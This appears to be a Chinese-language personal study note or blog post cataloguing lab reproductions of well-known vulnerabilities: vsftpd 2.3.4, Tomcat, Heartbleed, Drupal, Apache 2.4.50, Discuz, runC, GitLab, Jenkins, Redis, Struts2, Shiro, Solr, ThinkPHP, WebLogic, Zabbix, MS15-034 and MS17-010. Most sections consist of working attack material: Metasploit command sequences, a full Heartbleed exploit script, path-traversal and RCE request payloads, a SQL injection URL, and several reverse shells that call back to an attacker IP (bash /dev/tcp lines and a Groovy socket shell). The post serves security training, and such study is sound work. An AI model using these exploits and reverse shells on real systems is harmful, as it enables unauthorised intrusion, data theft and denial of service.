---
id: 1323
title: 通用漏洞
date: 2026-01-12
tags: [漏洞原理, Web安全, 2026]
status: published
author: K4
cover: null
---

在过去的漏洞原理的课程中，我们所传递的知识体系简单可以说成是burp启动，然后有指纹与无指纹两类。

但实际上，整个可以完整运行的IT系统涉及到相当多不可控的通用组件。

在我们基础篇的整合实验中，可以得到充分的体现： 

```
操作系统：Linux、windows...
系统服务：NFS、FTP...
web中间件：apache、tomcat、weblogic...
协议：HTTPS
开发框架：ThinkPHP、struts2...
通用CMS：wordpress....
...
```

而当这些拆解后的组件出现安全问题，对于系统的安全影响是同样的。


## 1 系统服务类--vsftp234

### 1.1 漏洞简介

当进行FTP认证时，如果用户名中包含:)，那么直接就触发监听6200端口的连接的shell。

### 1.2 影响范围

vsftpd2.3.4

### 1.3 漏洞复现

使用nmap扫描探测metasploitable靶机21端口

```
nmap -sV -p 21 IP
```


而通过版本号可以看到vsftpd的版本号为2.3.4

使用msf进行复现

```
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
set payload
set rhost IP
exploit
```


## 2 中间件类--tomcat

### 2.1 漏洞简介

当Tomcat提供远程管理的功能时，可以通过破解口令后部署恶意程序后，从而获取到主机shell。

### 2.2 影响范围

ALL

### 2.3 漏洞复现


使用nmap扫描探测metasploitable靶机8180端口

```
nmap -sV -p 8180 192.168.0.62
```


而通过浏览器打开后，可以看到Tomcat的管理页面。


使用msf进行口令破解

```
use auxiliary/scanner/http/tomcat_mgr_login
set rhosts 192.168.0.62
set rport 8180
set targeturi /manager/html
set threads 10
exploit
```


好吧:) 我们找到了用户名密码均为tomcat


继续使用msf获取shell

```
use exploit/multi/http/tomcat_mgr_upload
set rhosts 192.168.0.62
set rport 8180
set target /manager/html
set HttpUsername tomcat
set HttpPassword tomcat
set target 0
exploit
```


## 3 协议类--Heartbleed

### 3.1 漏洞简介

Openssl是一个安全套接字层密码库，囊括主要的密码算法、常用密钥、证书封装管理功能及实现ssl协议。http协议调用了ssl协议,那么他就变成了https。

 OpenSSL Heartbleed模块存在一个BUG，问题存在于ssl/dl_both.c文件中的心跳部分，当攻击者构造一个特殊的数据包，满足用户心跳包中无法提供足够多的数据会导致memcpy函数把SSLv3记录之后的数据直接输出，该漏洞导致攻击者可以远程读取存在漏洞版本的OpenSSL服务器内存中多达64K的数据。

此漏洞允许在正常情况下窃取受用于保护互联网的 SSL/TLS 加密保护的信息。SSL/TLS 为 Web、电子邮件、即时消息 (IM) 和一些虚拟专用网络 (VPN) 等应用程序提供 互联网上的通信安全和隐私。

### 3.2 影响范围

OpenSSL 1.0.2-beta

OpenSSL 1.0.1 - OpenSSL 1.0.1f

### 3.3 漏洞复现


使用msf检测是否存在Heartbleed漏洞

```
use auxiliary/scanner/ssl/openssl_heartbleed
set rhosts 192.168.0.104
set rport 8443
exploit
```


```
#!/usr/bin/python

# Quick and dirty demonstration of CVE-2014-0160 by Jared Stafford (jspenguin@jspenguin.org)
# The author disclaims copyright to this source code
# Minor customizations by Malik Mesellem (@MME_IT)

import sys
import struct
import socket
import time
import select
import re
from optparse import OptionParser

options = OptionParser(usage='%prog server [options]', description='Test for SSL heartbeat vulnerability (CVE-2014-0160)')
options.add_option('-p', '--port', type='int', default=8443, help='TCP port to test (default: 8443)')

def h2bin(x):
    return x.replace(' ', '').replace('\n', '').decode('hex')

hello = h2bin('''
16 03 02 00  dc 01 00 00 d8 03 02 53
43 5b 90 9d 9b 72 0b bc  0c bc 2b 92 a8 48 97 cf
bd 39 04 cc 16 0a 85 03  90 9f 77 04 33 d4 de 00
00 66 c0 14 c0 0a c0 22  c0 21 00 39 00 38 00 88
00 87 c0 0f c0 05 00 35  00 84 c0 12 c0 08 c0 1c
c0 1b 00 16 00 13 c0 0d  c0 03 00 0a c0 13 c0 09
c0 1f c0 1e 00 33 00 32  00 9a 00 99 00 45 00 44
c0 0e c0 04 00 2f 00 96  00 41 c0 11 c0 07 c0 0c
c0 02 00 05 00 04 00 15  00 12 00 09 00 14 00 11
00 08 00 06 00 03 00 ff  01 00 00 49 00 0b 00 04
03 00 01 02 00 0a 00 34  00 32 00 0e 00 0d 00 19
00 0b 00 0c 00 18 00 09  00 0a 00 16 00 17 00 08
00 06 00 07 00 14 00 15  00 04 00 05 00 12 00 13
00 01 00 02 00 03 00 0f  00 10 00 11 00 23 00 00
00 0f 00 01 01                                  
''')

hb = h2bin(''' 
18 03 02 00 03
01 40 00
''')

def hexdump(s):
    for b in xrange(0, len(s), 16):
        lin = [c for c in s[b : b + 16]]
        hxdat = ' '.join('%02X' % ord(c) for c in lin)
        pdat = ''.join((c if 32 <= ord(c) <= 126 else '.' )for c in lin)
        print '  %04x: %-48s %s' % (b, hxdat, pdat)
    print

def recvall(s, length, timeout=5):
    endtime = time.time() + timeout
    rdata = ''
    remain = length
    while remain > 0:
        rtime = endtime - time.time() 
        if rtime < 0:
            return None
        r, w, e = select.select([s], [], [], 5)
        if s in r:
            data = s.recv(remain)
            # EOF?
            if not data:
                return None
            rdata += data
            remain -= len(data)
    return rdata
        

def recvmsg(s):
    hdr = recvall(s, 5)
    if hdr is None:
        print 'Unexpected EOF receiving record header - server closed connection'
        return None, None, None
    typ, ver, ln = struct.unpack('>BHH', hdr)
    pay = recvall(s, ln, 10)
    if pay is None:
        print 'Unexpected EOF receiving record payload - server closed connection'
        return None, None, None
    print ' ... received message: type = %d, ver = %04x, length = %d' % (typ, ver, len(pay))
    return typ, ver, pay

def hit_hb(s):
    s.send(hb)
    while True:
        typ, ver, pay = recvmsg(s)
        if typ is None:
            print 'No heartbeat response received, server likely not vulnerable'
            return False

        if typ == 24:
            print 'Received heartbeat response:'
            hexdump(pay)
            if len(pay) > 3:
                print 'WARNING: server returned more data than it should - server is vulnerable!'
            else:
                print 'Server processed malformed heartbeat, but did not return any extra data.'
            return True

        if typ == 21:
            print 'Received alert:'
            hexdump(pay)
            print 'Server returned error, likely not vulnerable'
            return False

def main():
    opts, args = options.parse_args()
    if len(args) < 1:
        options.print_help()
        return

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    print 'Connecting...'
    sys.stdout.flush()
    s.connect((args[0], opts.port))
    print 'Sending Client Hello...'
    sys.stdout.flush()
    s.send(hello)
    print 'Waiting for Server Hello...'
    sys.stdout.flush()
    while True:
        typ, ver, pay = recvmsg(s)
        if typ == None:
            print 'Server closed connection without sending Server Hello.'
            return
        # Look for server hello done message.
        if typ == 22 and ord(pay[0]) == 0x0E:
            break

    print 'Sending heartbeat request...'
    sys.stdout.flush()
    s.send(hb)
    hit_hb(s)

if __name__ == '__main__':
    main()

```

使用如上的脚本进行数据读取。


## 4 通用cms类--drupal

### 4.1 漏洞简介

Drupal是开源CMS之一，Drupal是CMS内容管理系统，并且在世界各地使用，受到高度赞赏，Drupal可以作为开源软件免费使用。

### 4.2 漏洞复现

访问bwapp靶机的/drupal/路径


直接使用msf进行复现：

```
msfconsole
search drupal
exploit/unix/webapp/drupal_drupalgeddon2
set rhosts 192.168.0.104
set targeturi /drupal
exploit
```

![image-20221010185330135](../../../../root/cool/note/book/images/image-20221010185330135.png)


## 1、Apache HTTP Server 2.4.50 路径穿越漏洞

（CVE-2021-42013）
Apache HTTP Server是Apache基金会开源的一款流行的HTTP服务器。Apache官方在2.4.50版本中对
2.4.49版本中出现的目录穿越漏洞CVE-2021-41773进行了修复，但这个修复是不完整的，CVE-2021-
42013是对补丁的绕过。
攻击者利用这个漏洞，可以读取位于Apache服务器Web目录以外的其他文件，或者读取Web目录中的
脚本文件源码，或者在开启了cgi或cgid的服务器上执行任意命令。
这个漏洞可以影响Apache HTTP Server 2.4.49以及2.4.50两个版本。
漏洞环境
访问 http://your-ip:8083 即可看到Apache默认的 It works! 页面。


漏洞利用
我们使用CVE-2021-41773中的Payload已经无法成功利用漏洞了，说明2.4.50进行了修复。
但我们可以使用 .%%32%65 进行绕过（注意其中的 /icons/ 必须是一个存在且可访问的目录）：

可见，成功读取到 /etc/passwd ：

```
curl -v --path-as-is http://10.1.10.14:8083/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
```


在服务端开启了cgi或cgid这两个mod的情况下，这个路径穿越漏洞将可以执行任意命令：

```
curl -v --data "echo;id" 'http://10.1.10.14:8083/cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh'
```


## 2、Discuz 7.x/6.x 全局变量防御绕过导致代码执行

由于php5.3.x版本里php.ini的设置里 request_order 默认值为GP，导致 $_REQUEST 中不再包含
$_COOKIE ，我们通过在Cookie中传入 $GLOBALS 来覆盖全局变量，造成代码执行漏洞。
漏洞环境：ty2
漏洞利用
打开一篇贴子，刷新并使用burp抓包
并把Cookie替换为

```
 GLOBALS[_DCACHE][smilies][searcharray]=/.*/eui; GLOBALS[_DCACHE][smilies][replacearray]=phpinfo();
```


重新放包，成功展示phpinfo


使用poc获取权限

```
python2.7 dz72.py http://10.1.10.11:81 10 
展示10条数据
```


## 3、Docker逃逸--runC容器逃逸漏洞(CVE-2019-5736)

漏洞点在于runC，RunC是一个容器运行时，最初是作为Docker的一部分开发的，后来作为一个单独的
开源工具和库被提取出来。作为“低级别”容器运行时，runC主要由“高级别”容器运行时（例如Docker）
用于生成和运行容器，尽管它可以用作独立工具。
像Docker这样的“高级别”容器运行时通常会实现镜像创建和管理等功能，并且可以使用runC来处理与运
行容器相关的任务：创建容器、将进程附加到现有容器等。
在Docker 18.09.2之前的版本中使用了的runc版本小于1.0-rc6，因此允许攻击者重写宿主机上的runc
二进制文件，攻击者可以在宿主机上以root身份执行命令。
利用方式
宿主机利用攻击者提供的image来创建一个新的container 。拥有container root权限，并且该
container后续被docker exec attach。一句话描述，docker 18.09.2之前的runc存在漏洞，攻击者可以
修改runc的二进制文件导致提权。
影响版本
docker version <=18.09.2
RunC version <=1.0-rc6
漏洞复现：
环境：ty2
1.在kali安装go语言环境
下载地址 https://studygolang.com/dl解压到/usr/local下


```
tar -xzvf go1.21.3.linux-amd64.tar.gz -C /usr/local
```


vi /etc/profile
在文件最后加入
export PATH=$PATH:/usr/local/go/bin


执行命令：source /etc/profile使go环境变量生效

go version 查看版本


2.poc下载
git clone https://github.com/Frichetten/CVE-2019-5736-PoC
修改payload如下图两处

```
vi ccc.go
bash -i >& /dev/tcp/192.168.0.102/1234 0>&1
/bin/sh---->/bin/bash
```


编译生成payload

```
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build ccc.go
```


将go编译完成的main文件拷贝到docker容器中


```
docker cp ./ccc 66642c253a8a:/tmp
```


4.进入容器并执行攻击脚本

```
docker exec -it 66642c253a8a /bin/bash
修改权限
chmod 777 ccc
执行Payload
./ccc
```


5.攻击机kali监听

```
nc -lvvp 2333
```


6.触发docker逃逸漏洞
当管理员通过exec进入容器，从而触发Payload。

```
docker exec -it 66642c253a8a /bin/sh
```

在172.16.10.15上监听本地端口，成功获取宿主机反弹回来的shell。其他虚拟环境逃逸漏洞：


VMware 虚拟机逃逸漏洞
https://www.cnblogs.com/chenxuhua/p/vmware-escape.html
https://github.com/unamer/vmware_escape
kvm逃逸
https://v.qq.com/x/page/w3141fini4b.html

## 4、GitLab 远程命令执行漏洞（CVE-2021-22205）

GitLab是一款Ruby开发的Git项目管理平台。在11.9以后的GitLab中，因为使用了图片处理工具ExifTool
而受到漏洞CVE-2021-22204的影响，攻击者可以通过一个未授权的接口上传一张恶意构造的图片，进而
在GitLab服务器上执行任意命令。
漏洞环境(ty2)
访问http://your-ip 即可查看到GitLab的登录页面


漏洞复现
GitLab的/uploads/user接口可以上传图片且无需认证，利用poc.py脚本来测试这个漏洞：
1.攻击机kali开启监听

```
nc -lvp 5445
```


2.执行exp进行攻击

```bash
python exploit.py -t http://10.1.10.11 -c 'bash -i >&/dev/tcp/192.168.0.102/5445 0>&1'
```


3.回到攻击机kali发现已成功获得shell：


## 5、心脏滴血漏洞

概述
Heartbleed漏洞，也叫心脏滴血漏洞。是流行的OpenSSL加密软件库中的一个严重漏洞。这个弱点允许
窃取在正常情况下被用来保护互联网的SSL/TLS加密保护的信息。SSL/TLS为网络、电子邮件、即时消息
(IM)和一些虚拟专用网络(VPNs)等应用程序在互联网上提供通信安全和隐私。
Heartbleed漏洞是由于未能在memcpy()调用受害用户输入内容作为长度参数之前正确进行边界检查。
攻击者可以追踪OpenSSL所分配的64KB缓存、将超出必要范围的字节信息复制到缓存当中再返回缓存内
容，这样一来受害者的内存内容就会以每次64KB的速度进行泄露。我们可以通过该漏洞读取每次攻击泄
露出来的信息，所以可能也可以获取到服务器的私钥，用户cookie和密码等。

漏洞环境
成功访问 https://your-ip


漏洞验证
使用msf进行漏洞探测

```
msf6 > search heartbeat
msf6 > use auxiliary/scanner/ssl/openssl_heartbleed
```


```
msf6 auxiliary(scanner/ssl/openssl_heartbleed) > set rhosts 10.1.10.14
msf6 auxiliary(scanner/ssl/openssl_heartbleed) > exploit
```


使用heartbleed.py进行内存读取

可以用来读取cookie

```
python heartbleed.py 10.1.10.14 -p 443
```


## 6、Jenkins未授权访问漏洞

漏洞分析
漏洞描述：
Jenkins未授权访问管理控制台,可以通过脚本命令行执行系统命令。通过该漏洞,可以后台管理服务,通过
脚本命令行功能执行系统命令,如反弹shell,wget写webshell文件。
漏洞复现
启动靶机完成后可以成功访问 http://your-ip:8082
浏览器访问http://172.16.4.113:8082/manage,可以看到没有做任何限制,可以直接访问


点击“manage jenkins"--->”Script Console ”


执行系统命令,下图看到成功执行系统命令
println "id".execute().text


反弹shell

.3在Jenkins的脚本命令行执行反弹shell命令

代码如下

反弹shell
groovy 是一种 java 扩展语言，java 我们大致了解过皮毛，可以在idea新建项目，经过简单调整格式，本地测试可以运行，String cmd 是 shell 模式，在 win 下是 cmd.exe ,在linux下是/bin/bash

```
String host="172.16.10.15";
int port=4333;
String cmd="/bin/bash";
//ProcessBuilder创建操作系统进程
Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s=new Socket(host,port);
InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();
OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed())
{while(pi.available()>0)so.write(pi.read());while(pe.available()>0)so.write(pe.read());
    while(si.available()>0)po.write(si.read());so.flush();po.flush();Thread.sleep(50);try
{p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();
```

开启监听


开始攻击

成功反弹


## 7、Redis 未授权

Redis本质上也是一种键值数据库的，但它在保持键值数据库简单快捷特点的同时，又吸收了部分关系数
据库的优点。从而使它的位置处于关系数据库和键值数 据库之间。Redis不仅能保存Strings类型的数
据，还能保存Lists类型（有序）和Sets类型（无序）的数据，而且还能完成排序（SORT） 等高级功
能，在实现INCR，SETNX等功能的时候，保证了其操作的原子性，除此以外，还支持主从复制等功
能。，Redis也以消息队列的形式存在，作为内嵌的List存在，满足实时的高并发需求。而通常在一个电
商类型的数据处理过程之中，有关商品，热销，推荐排序的队列，通常存放在Redis之中，期间也包扩
Storm对于Redis列表的读取和更新。
Redis 默认情况下，会绑定在 0.0.0.0:6379，如果没有进行采用相关的策略，比如添加防火墙规则避免
其他非信任来源 ip 访问等，这样将会将 Redis 服务暴露到公网上，如果在没有设置密码认证（一般为
空）的情况下，会导致任意用户在可以访问目标服务器的情况下未授权访问 Redis 以及读取 Redis 的数
据。
漏洞环境
使用redis客户端工具访问ip:6379,即可连接redis

```
redis-cli -h 10.1.10.11 -p 6379
```


### redis弱口令爆破

```
search redis
use auxiliary/scanner/redis/redis_login
set rhorts 10.1.10.11
exploit
```


密码为空


## 8、S2-045 远程代码执行漏洞（CVE-2017-5638）

影响版本: Struts 2.3.5 - Struts 2.3.31, Struts 2.5 - Struts 2.5.10
Struts2是apache项目下的一个web 框架，目前web框架中非常流行的都是mvc设计模式、经典例子例
如：python的Django、Flask；java的ssm等。因为使用MVC设计模式，所以在框架内部处理用户数据
流参数的事后就不可避免的存在数据在不同层次流转的问题。struts2作为java的一款成熟的web框架，
自然也面临这个问题，于是struts2设计了一套OGNL的模式来操作。

漏洞环境
访问 http://your-ip:8001 即可看到ThinkPHP默认启动页面


Struts 2的特征值为 .action
http://10.1.10.14:8001/memoshow.action?id=3

漏洞验证
1.使用 struts全版本检测 工具进行漏洞检测
python struts-scan.py http://172.16.4.113:8001/memoshow.action?id=32. 使用


Struts2_T.jar 工具进行检测


## 9、Apache Shiro 1.2.4反序列化漏洞（CVE-2016-4437）

Apache Shiro是一款开源安全框架，提供身份验证、授权、密码学和会话管理。Shiro框架直观、易用，
同时也能提供健壮的安全性。
Apache Shiro 1.2.4及以前版本中，加密的用户信息序列化后存储在名为rememberMe的Cookie中。攻
击者可以使用Shiro的默认密钥伪造用户Cookie，触发Java反序列化漏洞，进而在目标机器上执行任意命
令。
漏洞环境
访问 http://your-ip:8081 可使用 admin:vulhub 进行登录。


漏洞验证
使用Shiroexploit.jar进行漏洞验证

```
java -jar Shiroexploit.jar
```


## 10、Solr Velocity模板注入漏洞(CVE-2019-17558)

Apache Solr 是一个开源的搜索服务器。 Solr是一个开源搜索平台，用于构建搜索应用程序。 它建立在
Lucene(全文搜索引擎)之上。 Solr是企业级的，快速的和高度可扩展的。 使用Solr构建的应用程序非常
复杂，可提供高性能。为了在CNET网络的公司网站上添加搜索功能，Yonik Seely于2004年创建了
Solr。并在2006年1月，它成为Apache软件基金会下的一个开源项目。并于2016年发布最新版本Solr
6.0，支持并行SQL查询的执行。Solr可以和Hadoop一起使用。由于Hadoop处理大量数据，Solr帮助我
们从这么大的源中找到所需的信息。不仅限于搜索，Solr也可以用于存储目的。像其他NoSQL数据库一
样，它是一种非关系数据存储和处理技术。总之，Solr是一个可扩展的，可部署，搜索/存储引擎，优化
搜索大量以文本为中心的数据。
在其 5.0.0 到 8.3.1版本中，用户可以注入自定义模板，通过Velocity模板语言执行任意命令。
漏洞环境
访问 http://your-ip:8983 即可查看到一个无需权限的Apache Solr服务。


漏洞验证

先创建core


报错

```
docker exec -ti 185630fc7885 bash
cp -r server/solr/configsets/_default/conf/ /var/solr/data/new_core
```


然后即可重新添加


我们先通过如下API获取所有的核心：

```
http://your-ip:8983/solr/admin/cores?indexInfo=false&wt=json
```

Vulhub里唯一的核心是 demo ：


使用poc进行漏洞利用

```
java -jar SolrVulScan1.0-linux64.jar
```


## 11、ThinkPHP5 5.0.22/5.1.29 远程代码执行漏洞

ThinkPHP是一款运用极广的PHP开发框架。其版本5中，由于没有正确处理控制器名，导致在网站没有
开启强制路由的情况下（即默认情况下）可以执行任意方法，从而导致远程命令执行漏洞。
漏洞环境
访问 http://your-ip:8002 即可看到ThinkPHP默认启动页面。


通过访问错误页面提示即可得知版本信息
http://10.1.10.14:8002/admin


漏洞复现
直接访问如下命令即可执行phpinfo：

```
http://10.1.10.14:8002/index.php?s=/Index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=-1
```


getshell


## 12、Weblogic 任意文件上传漏洞（CVE-2018-2894）

WebLogic是美国Oracle公司出品的一个application server，确切的说是一个基于JAVAEE架构的中间
件，WebLogic是用于开发、集成、部署和管理大型分布式Web应用、网络应用和数据库应用的Java应用
服务器。将Java的动态功能和Java Enterprise标准的安全性引入大型网络应用的开发、集成、部署和管
理之中。
CVE-2018-2894
为WebLogic管理端未授权的两个页面存在任意上传getshell漏洞，可直接获取权限。
利用该漏洞，可以上传任意jsp文件，进而获取服务器权限。
漏洞环境
访问 http://your-ip:7001/console ，即可看到后台登录页面。


漏洞验证
直接访问 http://your-ip:7001/ws_utc/config.do 页面


设置Work Home Dir为

```
/u01/oracle/user_projects/domains/base_domain/servers/AdminServer/tmp/_WL_internal/com.oracle.webservices.wls.ws-testclient-app-wls/4mcj4y/war/css
```

将目录设置为 ws_utc 应用的静态文件css目录，访问这个目录是无需权限的，这一点很重要。


上传并使用burp抓包，查看返回的数据包，其中有时间戳：


然后访问 http://your-ip:7001/ws_utc/css/config/keystore/[时间戳]_[文件名] ，即可执行webshell：

http://10.1.10.14:7001/ws_utc/css/config/keystore/1697113845309_12.jsp


webshell工具连接shell


## 13、zabbix SQL注入漏洞

漏洞描述
zabbix是一个开源的企业级性能监控解决方案。近日，zabbix的jsrpc的profileIdx2参数存在insert方式
的SQL注入漏洞，攻击者无需授权登陆即可登陆zabbix管理系统，也可通过script等功能轻易直接获取
zabbix服务器的操作系统权限。

http://10.1.10.14:8000/


浏览器输入payload

```
http://10.1.10.14:8000/jsrpc.php?type=9&method=screen.get&timestamp=1471403798083&pageFile=history.php&profileIdx=web.item.graph&profileIdx2=1+or+updatexml(1,md5(0x11),1)+or+1=1)%23&updateProfile=true&period=3600&stime=20160817050632&resourcetype=17
```


使用sqlmap进行利用

去除payload，保留纯净数据丢进sqlmap

```
http://10.1.10.14:8000/jsrpc.php?type=0&mode=1&method=screen.get&profileIdx=web.item.graph&resourcetype=17&profileIdx2=1
```


## ms15-034

CVE-2015-1635（MS15-034 ）。利用HTTP.sys的安全漏洞，攻击者只需要发送恶意的http请求数据
包，就可能远程读取IIS服务器的内存数据，或使服务器系统蓝屏崩溃。根据公告显示，该漏洞对服务器
系统造成了不小的影响，主要影响了包括Windows 7、Windows Server 2008 R2、Windows 8、
Windows Server 2012、Windows 8.1 和 Windows Server 2012 R2在内的主流服务器操作系统。
使用msf进行利用

```
msf6 > search ms15-034
msf6 > use auxiliary/dos/http/ms15_034_ulonglongadd
msf6 auxiliary(dos/http/ms15_034_ulonglongadd) > set rhosts 192.168.1.223
msf6 auxiliary(dos/http/ms15_034_ulonglongadd) > exploit
[*] Probably not vulnerable, will not dos it.
[*] Scanned 1 of 1 hosts (100% complete)
[*] Auxiliary module execution completed
msf6 auxiliary(dos/http/ms15_034_ulonglongadd) >
```

将目标主机打成蓝屏即为攻击成功

## ms17-010

EternalBlue是指Windows系统的445端口上的SMB（Server Message Block）协议存在的一个特定漏洞
的利用工具，通过使用该工具攻击具有这个特定漏洞的SMB协议，即可获得该系统的Shell。WannaCry
勒索病毒是不法分子利用NSA（National Security Agency，美国国家安全局）泄露的危险漏洞
“EternalBlue”（永恒之蓝）进行传播 。勒索病毒肆虐，俨然是一场全球性互联网灾难，给广大电脑用户
造成了巨大损失。最新统计数据显示，100多个国家和地区超过10万台电脑遭到了勒索病毒攻击、感
染。
使用msf进行漏洞利用

```
search ms17-010
use exploit/windows/smb/ms17_010_eternalblue
set rhosts 192.168.1.223
exploit
shell
```


> 本文整理自个人知识库笔记，用于防御研究与技术分享。请勿对未授权系统使用。
